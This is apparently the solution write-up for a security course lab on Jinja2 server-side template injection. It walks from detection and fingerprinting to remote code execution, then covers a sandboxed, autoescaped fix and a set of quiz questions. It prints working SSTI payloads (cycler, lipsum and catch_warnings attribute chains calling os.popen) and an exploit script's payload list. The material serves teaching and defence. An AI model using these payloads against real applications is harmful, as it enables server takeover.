# Solution — Lab 07.3 Server-side template injection: Jinja2 → RCE

> **Spoiler warning.** This is the complete answer. Try the hints in [LAB.md](LAB.md) first.
> **Time to follow along:** 40–60 min · **Where to run it:** Linux/macOS with Python 3. This lab needs the `jinja2` package, so run everything with the lab's venv.
> All commands are run from the lab directory unless stated otherwise:
> `modules/07-injection/labs/ssti-jinja2`
>
> First-time setup (also done automatically by `test.sh`):
> ```bash
> python3 -m venv .venv && .venv/bin/pip install -r requirements.txt
> ```
> Then use `.venv/bin/python` everywhere below. Outputs were captured with Jinja2 3.1.6, Python 3.13, container running as root.

---

## 1. The bug in one paragraph

`vulnerable/server.py` line 30 builds the template by **string concatenation**: `env.from_string("<h1>Hello " + name + "!</h1>")`. The user's `name` becomes part of the template *source code*, which Jinja2 then compiles. So `{{ ... }}` in `name` is not printed; it is evaluated as a Jinja2 expression, which is a thin layer over Python. From any object the template can reach, you can walk Python's attribute graph to the `os` module and call `os.popen('id')`. That's remote code execution. The `Environment()` on line 16 has no autoescape and no sandbox, so nothing stands in the way.

## 2. Background you need

Read [Module 07 README, §5 Server-side template injection (SSTI)](../../README.md#5-server-side-template-injection-ssti).

SSTI is code/data confusion one level up from SQLi. A template has two parts:
- the **source** (code): `"<h1>Hello {{ name }}!</h1>"` — the fixed layout with `{{ }}` holes;
- the **context** (data): `{"name": "bob"}` — the values poured into the holes at render time.

Safe templating puts user input in the *context*. This lab put it in the *source*, so the user writes template code.

Why `{{ ... }}` reaches `os`: Jinja2 attribute access (`a.b`, `a['b']`) maps onto Python attribute access. Every Python function has `__globals__`, the dict of the module it was defined in. A Jinja2 global like `cycler` is a class whose `__init__` is a plain function defined in `jinja2.utils`, a module that imported `os`. So `cycler.__init__.__globals__.os` *is* the real `os` module.

```
  cycler           (a Jinja2 global, a class)
   .__init__       (a Python function object)
     .__globals__  (dict of module jinja2.utils)
       .os         (jinja2.utils imported os)
         .popen('id').read()      ← runs a shell command
```

## 3. Step-by-step walkthrough

### Step 1 — Start the server and send a normal request

```bash
# dir: modules/07-injection/labs/ssti-jinja2
.venv/bin/python vulnerable/server.py 19073 &
echo $!
curl -s "localhost:19073/greet?name=bob"
```
```
<h1>Hello bob!</h1>
```

### Step 2 — Detect: is input evaluated or just reflected?

```bash
curl -s -G localhost:19073/greet --data-urlencode "name={{7*7}}"
```
```
<h1>Hello 49!</h1>
```
**What it means:** `49`, not the literal `{{7*7}}`. The server *evaluated* an expression. If it had shown `{{7*7}}` unchanged, that would be plain reflection (an XSS concern, not SSTI). `49` means SSTI.

### Step 3 — Fingerprint the engine

```bash
curl -s -G localhost:19073/greet --data-urlencode "name={{7*'7'}}"
```
```
<h1>Hello 7777777!</h1>
```
**What it means:** `7 * '7'` is Python string repetition → `'7777777'`. Jinja2 (Python) gives this; Twig (PHP) would give `49`. So we're in Jinja2.

Check that other engines' syntaxes do nothing (confirms we're not in Smarty/ERB/Ruby):
```bash
for p in '${7*7}' '<%= 7*7 %>' '#{7*7}'; do printf "%-12s " "$p"; curl -s -G localhost:19073/greet --data-urlencode "name=$p"; echo; done
```
```
${7*7}       <h1>Hello ${7*7}!</h1>
<%= 7*7 %>   <h1>Hello <%= 7*7 %>!</h1>
#{7*7}       <h1>Hello #{7*7}!</h1>
```
Only `{{ }}` is interpreted. Jinja2 confirmed.

### Step 4 — Escalate to RCE

```bash
curl -s -G localhost:19073/greet --data-urlencode "name={{ cycler.__init__.__globals__.os.popen('id').read() }}"
```
```
<h1>Hello uid=0(root) gid=0(root) groups=0(root)
!</h1>
```
**That's RCE.** `id` ran on the server; its output landed in the greeting. (The newline is `id`'s own trailing newline, now inside the `<h1>`.)

A second path, via the `lipsum` global:
```bash
curl -s -G localhost:19073/greet --data-urlencode "name={{ lipsum.__globals__['os'].popen('id').read() }}"
```
```
<h1>Hello uid=0(root) gid=0(root) groups=0(root)
!</h1>
```

### Step 5 — Run the exploit script, then stop the server

```bash
.venv/bin/python exploit/exploit.py 19073; echo "exit code: $?"
```
```
[probe] {{7*7}} -> '<h1>Hello 49!</h1>'
[fingerprint] {{7*'7'}} -> '<h1>Hello 7777777!</h1>'
[+] {{ cycler.__init__.__globals__.os.popen('id').read() }}... -> '<h1>Hello uid=0(root) gid=0(root) groups=0(root)\n!</h1>'
EXPLOIT SUCCEEDED (remote code execution via SSTI)
exit code: 0
```
```bash
kill %1
```

## 4. The exploit, explained

```python
PAYLOADS = [
    "{{ cycler.__init__.__globals__.os.popen('id').read() }}",
    "{{ lipsum.__globals__['os'].popen('id').read() }}",
    "{% for c in ''.__class__.__mro__[1].__subclasses__() %}{% if c.__name__ == 'catch_warnings' %}"
    "{{ c.__init__.__globals__['__builtins__']['__import__']('os').popen('id').read() }}{% endif %}{% endfor %}",
]
```
Three independent escalation chains:
1. **`cycler`** — a Jinja2 global class. `.__init__.__globals__.os` reaches the `os` imported by `jinja2.utils`.
2. **`lipsum`** — another Jinja2 global function; `.__globals__['os']` is the same idea, one hop shorter.
3. **Generic chain** — needs no Jinja-specific global. Start from a string literal `''`, go to its class (`str`), up the MRO to `object` (`__mro__[1]`), enumerate *all* subclasses, find `catch_warnings` (whose `__init__.__globals__` exposes `__builtins__`), then `__import__('os')`. This one works in *any* Jinja2 context, which is why it's the fallback.

```python
probe = greet(port, "{{7*7}}")                  # detect
greet(port, chr(123)*2 + chr(55) + '*' + repr('7') + chr(125)*2)   # {{7*'7'}} fingerprint
for p in PAYLOADS:
    out = greet(port, p)
    hit = "uid=" in out                         # success = id output came back
```
Detect → fingerprint → escalate, exactly the real SSTI methodology. (The `chr(...)` dance just builds `{{7*'7'}}` without quoting headaches.)

The `--legit` mode checks that `name=bob` renders `Hello bob!` and that `<b>x</b>` comes back **HTML-escaped** (`&lt;b&gt;`), so the fix must also stop XSS, not just RCE.

## 5. The fix, explained

Key diff (`diff -u vulnerable/server.py patched/server.py`):

```diff
-from jinja2 import Environment
+from jinja2.sandbox import SandboxedEnvironment

-env = Environment()  # no autoescape, no sandbox
+env = SandboxedEnvironment(autoescape=True)
+GREETING = env.from_string("<h1>Hello {{ name }}!</h1>")   # compiled once, constant source
 ...
-        name = parse_qs(u.query).get("name", ["world"])[0]
-        # BUG: user input becomes part of the template source code.
-        template = env.from_string("<h1>Hello " + name + "!</h1>")
-        try:
-            body = template.render().encode()
-            code = 200
-        except Exception as e:
-            body, code = f"template error: {e}".encode(), 500
-        self.send_response(code)
+        name = parse_qs(u.query).get("name", ["world"])[0][:100]
+        body = GREETING.render(name=name).encode()
+        self.send_response(200)
```

| Change | Why it closes the hole |
|---|---|
| **Constant template source** + `name` passed via `render(name=name)` | This is the fix. The attacker's `{{ ... }}` is now just a *string value* substituted into the `{{ name }}` hole. It is printed, never compiled. No template code from the user. |
| **`autoescape=True`** | The substituted value is HTML-escaped, so `<b>` becomes `&lt;b&gt;`. Stops the reflected-XSS bug that would otherwise replace the RCE. |
| **`SandboxedEnvironment`** | Defence in depth, for the day a feature legitimately lets users author templates. It intercepts attribute access and blocks dunder attributes / unsafe callables. |
| `[:100]` length cap | Minor hardening. |

**Proof the main fix works** (concatenation gone):
```bash
.venv/bin/python patched/server.py 19073 &
curl -s -G localhost:19073/greet --data-urlencode "name={{7*7}}"; echo
curl -s -G localhost:19073/greet --data-urlencode "name=<b>x</b>"; echo
curl -s -G localhost:19073/greet --data-urlencode "name={{ cycler.__init__.__globals__.os.popen('id').read() }}"; echo
kill %1
```
```
<h1>Hello {{7*7}}!</h1>
<h1>Hello &lt;b&gt;x&lt;/b&gt;!</h1>
<h1>Hello {{ cycler.__init__.__globals__.os.popen(&#39;id&#39;).read() }}!</h1>
```
`{{7*7}}` is printed verbatim, `<b>` is escaped, the RCE payload is just text.

**Proof the sandbox layer also independently blocks the chains** (even if a template *were* user-authored):
```bash
.venv/bin/python - <<'EOF'
from jinja2.sandbox import SandboxedEnvironment
env = SandboxedEnvironment(autoescape=True)
for p in ["{{ cycler.__init__.__globals__.os.popen('id').read() }}",
          "{{ lipsum.__globals__['os'] }}",
          "{{ ''.__class__.__mro__[1].__subclasses__() }}"]:
    try:
        env.from_string(p).render(); print("NOT blocked:", p)
    except Exception as e:
        print(type(e).__name__ + ":", str(e)[:60])
EOF
```
```
SecurityError: access to attribute '__init__' of 'type' object is unsafe.
SecurityError: access to attribute '__globals__' of 'function' object is unsafe.
SecurityError: access to attribute '__class__' of 'str' object is unsafe.
```

**What it still does NOT cover / caveats:**
- **The sandbox is not the primary fix, and it has a history of escapes:** CVE-2016-10745 (`str.format`), CVE-2019-10906 (`str.format_map`), CVE-2024-56326, CVE-2025-27516 (`|attr`). Never rely on the sandbox alone.
- If users **must** author templates, prefer a logic-less language (Mustache/Handlebars without helpers, Liquid), render in an isolated worker with no secrets and no network, and keep Jinja2 patched.
- Autoescape is HTML-context escaping; values placed in JS/CSS/attribute/URL contexts need context-aware handling (Module 08).

## 6. Verify

```bash
# dir: modules/07-injection/labs/ssti-jinja2   (stop any server on 19073 first)
bash test.sh; echo "exit code: $?"
```
`test.sh` creates `.venv` if needed, then runs the exploit against both servers. Real output (trimmed):
```
== exploit vs vulnerable ==
[probe] {{7*7}} -> '<h1>Hello 49!</h1>'
[fingerprint] {{7*'7'}} -> '<h1>Hello 7777777!</h1>'
[+] {{ cycler.__init__.__globals__.os.popen('id').read() }}... -> '<h1>Hello uid=0(root) gid=0(root) groups=0(root)\n!</h1>'
EXPLOIT SUCCEEDED (remote code execution via SSTI)
== exploit vs patched ==
[probe] {{7*7}} -> '<h1>Hello {{7*7}}!</h1>'
[fingerprint] {{7*'7'}} -> '<h1>Hello {{7*&#39;7&#39;}}!</h1>'
[-] {{ cycler.__init__.__globals__.os.popen('id').read() }}... -> '<h1>Hello {{ cycler... }}!</h1>'
[-] {{ lipsum... }}... -> '...'
[-] {% for c in ''.__class__... -> '...'
EXPLOIT FAILED
== functional check vs patched ==
greeting=True escaped=True
PASS: exploit succeeds on vulnerable, fails on patched
exit code: 0
```

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| `ModuleNotFoundError: No module named 'jinja2'` | Ran with system `python3` | Use `.venv/bin/python`, or create the venv first |
| `{{7*7}}` shows up literally on the *vulnerable* server | Your shell ate the braces, or you sent it as a path not a query | Use `curl -G --data-urlencode "name={{7*7}}"` |
| `curl` prints nothing / connection refused | Server not up yet, or wrong port | Wait a second after starting; use 19073 |
| Payload returns `template error: ...` | Typo in the attribute chain, or the chosen global/subclass differs in your Jinja/Python version | Try the `lipsum` chain or the generic `catch_warnings` chain |
| RCE works but you wanted output and see none | The command produced no stdout, or you forgot `.read()` | Append `.read()` to the `popen(...)` result |
| Patched server renders `{{7*7}}` literally and you think it's broken | That's correct behaviour | Input is now data; it's supposed to be printed, not evaluated |
| `Address already in use` | Old server still on 19073 | `kill %1` or `pkill -f "server.py 19073"` |

## 8. Check your understanding

1. How do you tell SSTI apart from reflected XSS with a single probe?
   <details><summary>Answer</summary>Send <code>{{7*7}}</code>. If the response contains <code>49</code>, the server evaluated it → SSTI. If it contains the literal <code>{{7*7}}</code> (possibly HTML-escaped), it's only reflected → an XSS question, not SSTI.</details>

2. Why does `cycler.__init__.__globals__.os` give you the real `os` module?
   <details><summary>Answer</summary><code>cycler.__init__</code> is a normal Python function; <code>__globals__</code> is the namespace of the module it was defined in (<code>jinja2.utils</code>), which did <code>import os</code>. So <code>.os</code> is that module object, with <code>popen</code> and friends.</details>

3. What is the single change that actually fixes this bug, and why is the sandbox not it?
   <details><summary>Answer</summary>Making the template source a constant and passing <code>name</code> through the render context, so user input is data, not code. The sandbox is defence in depth: it has had multiple documented escapes, so relying on it alone is risky.</details>

4. After the fix, `name={{7*7}}` renders `{{7*7}}` verbatim. Is that a bug?
   <details><summary>Answer</summary>No. The value is now inert data substituted into a fixed <code>{{ name }}</code> slot; printing it literally (HTML-escaped) is exactly correct.</details>

5. A feature legitimately needs users to supply templates. What do you do instead of concatenating into source?
   <details><summary>Answer</summary>Use a logic-less engine (Mustache/Handlebars without helpers, Liquid), or render untrusted templates in an isolated, network-less, secret-less sandbox worker, keep the engine patched, and never expose Python objects to the context. A SandboxedEnvironment helps but is not sufficient by itself.</details>
